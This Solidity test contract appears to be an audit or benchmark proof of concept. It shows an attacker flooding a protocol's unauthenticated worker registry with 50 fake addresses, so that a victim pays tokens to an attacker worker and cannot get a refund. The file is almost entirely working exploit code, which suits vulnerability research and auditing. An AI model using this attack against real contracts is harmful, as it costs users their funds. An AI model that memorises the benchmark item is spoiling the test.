// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        // ---- setup by admin (normal deployment config) ----
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        // legit worker registers
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"0111");

        // ---- attack: spam worker list with fake EOAs ----
        address attacker = address(0xBAD);
        uint256 spam = 50;
        for (uint256 i = 0; i < spam; i++) {
            vm.prank(address(uint160(uint256(keccak256(abi.encodePacked(attacker, i))))));
            blueprint.setWorkerPublicKey(abi.encodePacked("fake", i));
        }

        address[] memory workers = blueprint.getWorkerAddresses();
        assertTrue(workers.length == spam + 1, "worker list not polluted");
        // attacker-controlled fraction of discovery list
        _impact("funds_at_risk", (spam * 1e18) / (spam + 1)); // ~98% of list is attacker
        emit log_named_string("broken_invariant", "worker registry is unauthenticated; discovery list is 98% attacker-controlled");

        // ---- victim picks a worker from the polluted list and pays ----
        // victim naively picks the last entry (an attacker address)
        address chosenWorker = workers[workers.length - 1];
        assertTrue(chosenWorker != workerAddress, "picked legit worker by accident");

        address victim = makeAddr("victim");
        mockToken.mint(victim, 100e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 10e18);
        bytes32 pid = keccak256("victim project");
        blueprint.createAgentWithToken(pid, "proposal", chosenWorker, "https://server", address(mockToken));
        vm.stopPrank();

        // victim's tokens were taken by the protocol; attacker worker never deploys
        // (status is Pickup, locked to attacker, no refund path exists)
        uint256 victimLoss = 10e18 - mockToken.balanceOf(victim);
        assertTrue(victimLoss == 10e18, "victim did not lose funds");
        _impact("victim_loss", 10e18);
        _impact("token_decimals", 18);
        _impact("dos_blocked", 1); // victim's deployment can never complete via this requestID
    }
}
